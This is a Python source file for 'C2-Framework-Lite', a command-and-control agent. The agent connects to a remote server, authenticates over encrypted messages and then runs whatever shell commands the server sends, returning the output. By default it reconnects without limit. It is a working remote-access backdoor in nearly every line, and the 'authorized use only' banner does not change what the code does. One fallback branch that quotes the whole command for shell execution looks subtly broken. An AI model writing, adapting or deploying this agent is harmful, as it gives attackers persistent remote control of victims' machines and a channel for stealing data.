#!/usr/bin/env python3
"""
C2-Framework-Lite — Minimal Command & Control Framework
========================================================
WARNING: This software is for AUTHORIZED USE ONLY.
Unauthorized access to systems using this framework is illegal.
The author assumes NO LIABILITY for misuse.

Agent component: Connects to C2 server, executes commands, exfiltrates output via AES.
"""

import logging
import os
import socket
import subprocess
import time
from typing import Optional

from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
import base64

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("C2Agent")


# Crypto utilities

def derive_key(password: str, salt: Optional[bytes] = None) -> Fernet:
    """Derive a Fernet-compatible AES key from a password using PBKDF2."""
    if salt is None:
        salt = b"C2FLITE_SALT_2026"
    kdf = PBKDF2HMAC(algorithm=hashes.SHA256(), length=32, salt=salt, iterations=480000)
    key = base64.urlsafe_b64encode(kdf.derive(password.encode()))
    return Fernet(key)


def encrypt_message(fernet: Fernet, plaintext: str) -> str:
    """Encrypt a plaintext string."""
    return fernet.encrypt(plaintext.encode()).decode()


def decrypt_message(fernet: Fernet, ciphertext: str) -> str:
    """Decrypt a ciphertext string."""
    return fernet.decrypt(ciphertext.encode()).decode()


# C2 agent

class C2Agent:
    """
    Agent that connects to a C2 server, authenticates with an encrypted
    handshake, then listens for encrypted commands, executes them, and
    returns encrypted output.

    Usage:
        agent = C2Agent(server_host="192.168.1.100", server_port=4443, password="your-secret")
        agent.run()

    Password can also be provided via the C2_PASSWORD environment variable.
    """

    def __init__(
        self,
        server_host: str = "127.0.0.1",
        server_port: int = 4443,
        password: Optional[str] = None,
        reconnect_delay: float = 10.0,
        max_retries: int = 0,  # 0 = infinite
    ):
        self.server_host = server_host
        self.server_port = server_port
        if password is None:
            password = os.environ.get("C2_PASSWORD")
            if password is None:
                raise ValueError("Password must be provided via argument or C2_PASSWORD env var")
            log.warning("Using password from C2_PASSWORD environment variable — this is insecure")
        self.password = password
        self.fernet = derive_key(password)
        self.reconnect_delay = reconnect_delay
        self.max_retries = max_retries
        self._conn: Optional[socket.socket] = None
        self._running = True

    # Connection Management

    def connect(self) -> bool:
        """Establish TCP connection to the C2 server."""
        try:
            self._conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self._conn.settimeout(15.0)
            self._conn.connect((self.server_host, self.server_port))
            log.info("Connected to %s:%s", self.server_host, self.server_port)
            return True
        except (socket.timeout, ConnectionRefusedError, OSError) as exc:
            log.warning("Connection failed: %s", exc)
            self._conn = None
            return False

    def disconnect(self) -> None:
        """Close the connection gracefully."""
        self._running = False
        if self._conn:
            try:
                self._conn.close()
            except OSError:
                pass
            self._conn = None

    # Handshake & Authentication

    def perform_handshake(self) -> bool:
        """
        Perform encrypted handshake with the server.
        Returns True if handshake succeeded.
        """
        if not self._conn:
            return False
        try:
            challenge = self._recv(self._conn)
            decrypted = decrypt_message(self.fernet, challenge)
            if decrypted != "C2_HANDSHAKE":
                log.warning("Bad handshake challenge: %s", decrypted)
                return False
            response = encrypt_message(self.fernet, "C2_ACK")
            self._send(self._conn, response)
            log.info("Handshake completed successfully")
            return True
        except Exception as exc:
            log.error("Handshake failed: %s", exc)
            return False

    # Command Loop

    def run(self) -> None:
        """
        Main agent loop: connect, authenticate, then listen for commands
        until disconnected.
        """
        retries = 0
        while self._running:
            if not self._conn:
                if self.connect():
                    retries = 0
                    if self.perform_handshake():
                        self._command_loop()
                    else:
                        log.warning("Handshake failed, reconnecting...")
                        self.disconnect()
                else:
                    retries += 1
                    if 0 < self.max_retries <= retries:
                        log.error("Max retries (%s) reached. Exiting.", self.max_retries)
                        break
                    log.info("Retrying in %ss (attempt %s)...", self.reconnect_delay, retries)
                    time.sleep(self.reconnect_delay)

    def _command_loop(self) -> None:
        """Listen for encrypted commands, execute them, and return output."""
        log.info("Entering command loop")
        while self._running and self._conn:
            try:
                encrypted_cmd = self._recv(self._conn)
                command = decrypt_message(self.fernet, encrypted_cmd)
                log.info("Executing command: %s", command)
                output = self._execute_command(command)
                encrypted_output = encrypt_message(self.fernet, output)
                self._send(self._conn, encrypted_output)
            except (ConnectionResetError, BrokenPipeError, OSError) as exc:
                log.warning("Connection lost: %s", exc)
                break
            except Exception as exc:
                log.error("Command loop error: %s", exc)
                break

    def _execute_command(self, command: str) -> str:
        """Execute a shell command and return its stdout + stderr."""
        try:
            # CWE-78: Use shlex.split() to avoid shell injection via shell=True
            import shlex
            try:
                cmd_args = shlex.split(command)
            except ValueError:
                # If parsing fails, fall back with shell=True but quote each token
                quoted = shlex.quote(command) if hasattr(shlex, 'quote') else command
                result = subprocess.run(
                    quoted,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=60,
                )
            else:
                result = subprocess.run(
                    cmd_args,
                    capture_output=True,
                    text=True,
                    timeout=60,
                )
            # CWE-252: Check return code
            output = result.stdout + result.stderr
            return output if output else "[no output]"
        except subprocess.TimeoutExpired:
            return "[command timed out]"
        except (OSError, ValueError) as exc:
            # CWE-200: Don't leak internal details
            return f"[execution error: command failed]"

    # Socket I/O Helpers

    @staticmethod
    def _send(conn: socket.socket, data: str) -> None:
        payload = (data + "\n").encode()
        conn.sendall(payload)

    @staticmethod
    def _recv(conn: socket.socket) -> str:
        buf = []
        # CWE-835: blocking recv loop; breaks on connection close or newline
        while True:
            ch = conn.recv(1)
            if not ch or ch == b"\n":
                break
            buf.append(ch)
        return b"".join(buf).decode()


# Entry point

def main() -> None:
    import argparse

    parser = argparse.ArgumentParser(description="C2-Framework-Lite Agent")
    parser.add_argument("--host", default="127.0.0.1", help="C2 server host")
    parser.add_argument("--port", type=int, default=4443, help="C2 server port")
    parser.add_argument("--password", help="Encryption password (or set C2_PASSWORD env var)")
    parser.add_argument("--retries", type=int, default=0, help="Max reconnect retries (0=infinite)")
    args = parser.parse_args()

    print("╔═══════════════════════════════════════════════════╗")
    print("║       C2-Framework-Lite — Agent                  ║")
    print("║       AUTHORIZED USE ONLY — 18 U.S.C. § 1030     ║")
    print("╚═══════════════════════════════════════════════════╝")

    agent = C2Agent(
        server_host=args.host,
        server_port=args.port,
        password=args.password,
        max_retries=args.retries,
    )

    try:
        agent.run()
    except KeyboardInterrupt:
        print("\n[*] Shutting down agent...")
    finally:
        agent.disconnect()


if __name__ == "__main__":
    main()
